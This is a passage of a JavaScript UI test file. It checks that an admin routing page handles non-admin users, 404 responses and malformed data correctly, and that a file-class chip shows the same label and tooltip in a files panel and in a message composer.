  const host = routingHost(ROUTING(), { isAdmin: false });
  const root = document.createElement("main");
  await admin.render(root, "routing", host.ctx);
  assert.match(shownText(root), /These pages are for admins\./);
  assert.equal(host.log.length, 0, "the route is not even asked");
  assert.equal(host.timers.length, 0);

  const old = routingHost();
  old.routes["GET /api/v1/admin/routing"] = () => ({ status: 404, body: { error: { code: "not_found", message: "not found" } } });
  await admin.render(root, "routing", old.ctx);
  assert.match(shownText(root), /not found/);
  assert.equal(old.timers.length, 0, "nothing is polled for a page that could not be loaded");

  const odd = routingHost({ index: null, models: [{ id: "coder", health: null, queue: null }, null, { id: 7 }], tasks: [null, { type: "x" }], gateway: null });
  await admin.render(root, "routing", odd.ctx);
  assert.match(shownText(rowOf(root, "coder")), /— of —/, "a number that is not there is a dash, not a guess");
  assert.match(shownText(root), /prices not read yet/);
  assert.match(shownText(root), /The index has no warnings\./);
});

test("files panel: a class has the name the composer's chip and the message's file card give it", async () => {
  const { attachmentChips } = await load("views/cards.js");
  const panel = await opened(server({ list: [fileOf({ id: LOG, origin: "upload", name: "app.log", kind: "log", classes: ["external"], version: 1 })] }), { name: null });
  const chipOf = (node) => byClass(node, "cls-external")[0];
  const box = document.createElement("div");
  box.append(...[attachmentChips([{ file_id: LOG, name: "app.log", version: 1, classes: ["external"] }])].flat());
  assert.equal(chipOf(panel.node).textContent, "external");
  assert.equal(chipOf(panel.node).textContent, chipOf(box).textContent);
  assert.equal(chipOf(panel.node).title, chipOf(box).title);
  assert.match(chipOf(panel.node).title, /ordinary uploaded file/, "and says that it is the class of an ordinary file");
});
